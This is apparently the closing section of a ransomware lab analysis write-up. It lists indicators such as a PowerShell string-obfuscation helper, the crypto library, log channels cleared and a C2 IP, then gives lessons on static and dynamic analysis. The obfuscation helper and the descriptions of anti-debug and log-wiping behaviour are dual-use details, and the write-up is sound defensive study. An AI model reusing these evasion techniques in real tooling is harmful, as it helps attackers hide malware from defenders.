| CVE | `CVE-2025-61155` |
| Shared PowerShell obfuscation fn | `cS` (`function cS([int[]]$a){-join($a|%{[char]$_})}`) |
| Crypto library | LibTomCrypt (statically linked) |
| Hash construction | `chc_hash` (CHC, AES/Rijndael-based) |
| RSA key size | RSA-4096, DER-encoded SPKI, 550 bytes |
| Secure RNG primary/fallback | `rand_s` (`msvcrt.dll`) → `SystemFunction036` (`advapi32.dll`) |
| Anti-debug exception code | `0x406D1388` (MS_VC_EXCEPTION / SetThreadName) |
| Process-lock killer | `RstrtMgr.DLL` (Windows Restart Manager) |
| Excluded directories (count) | 14 (incl. hidden `Boot`) |
| Event Log channels cleared | 5 (Application, Security, Setup, System, Forwarded Events) |
| Ransom Organization ID | `39J3LPOYPTPOK1HCQ4CVEH395SORZKL8LOV5G4KB3UEKFDG6M8ID3970QLUR` |

Identity/Host

| Type | Value |
| --- | --- |
| Host | `DESKTOP-WS01` |
| User | `jmartin` |
| Domain | `lineGroup.local` |

# Lab Insights

- Dynamically-resolved APIs defeat static `xref` analysis by design. Multiple critical mechanisms in this lab (`EvtClearLog`, `AddVectoredExceptionHandler`, `RaiseException`) showed zero static call-site `xrefs` in both IDA and Ghidra because they were resolved at runtime via `GetProcAddress`-style patterns rather than direct imports. The reliable workaround was consistently the same: pivot from "where is this called" to "what data (strings, byte blobs, constants) sits near the API name in `.rdata`/`.data`," since malware authors can obfuscate call sites but rarely bother hiding the supporting data.
- TLS callbacks are a two-edged sword for analysts. They're a legitimate pre-entry-point packer mechanism, but they also silently defeat "suspend on process entry" breakpoints in debuggers — every live-debugging attempt at the anti-debug question failed until the investigation correctly identified that the check lived in a VEH handler registered mid-execution (via `AddVectoredExceptionHandler`), not inside the TLS callback unpacking logic. Lesson: don't assume "early execution issue" always means "TLS callback" — verify which specific code region actually owns the behavior before designing a debugging strategy around it.
- Automated string/byte extraction tools are lossy, not authoritative. Both the Q18 (event log channel count) and Q24 (exclusion directory count) questions had answers that were undercounted by IDA's default string detector and only fully resolved by manually inspecting raw disassembly bytes in unexplained address gaps. Ghidra's string parser outperformed IDA's in several cases (e.g. catching Security when IDA's didn't) — cross-tool verification, not single-tool trust, is what closed the gap.
- Statically-linked open-source libraries (`LibTomCrypt`) leak enormous amounts of free intelligence when compiled with debug assertions left in. Full relative source file paths (`src`/`pk`/`rsa`/`rsa_import.c`, `src`/hashes/`chc`/`chc.c`) directly named the exact cryptographic construction in use, turning what would otherwise require deep binary diffing into simple string reads.
- DER/ASN.1 structure is learnable from first principles with a live comparison. Rather than treating the 30 82 02 22 header as a memorized signature, generating real RSA-2048 and RSA-4096 keys locally with openssl and comparing byte-for-byte against the embedded key in the binary turned an abstract encoding rule into directly verified ground truth — worth doing any time a CTF/lab claims a "standard format size" rather than trusting it blindly.
- Live detonation is a legitimate (if risky) dynamic analysis technique when the environment is disposable. Two full ransomware detonations destroyed the analysis VM (including tooling's own license files), but also produced the ransom note, encrypted-extension confirmation, and RstrtMgr.DLL module-load evidence that no amount of static analysis alone surfaced — accepting that tradeoff on a renewable CCD lab VM was the right call once static/dynamic-with-debugger avenues were genuinely exhausted.
- Attacker infrastructure reuse across kill-chain stages is a strong correlation signal. The same C2 IP (16.16.200.35) hosted the ClickFix lure page, served the initial loader, delivered the reverse-shell C2 channel, and later served the log-cleanup script — a single IP anchoring four distinct attack-chain stages made pivoting and confidence-building across Sysmon events far faster than treating each stage as an independent unknown.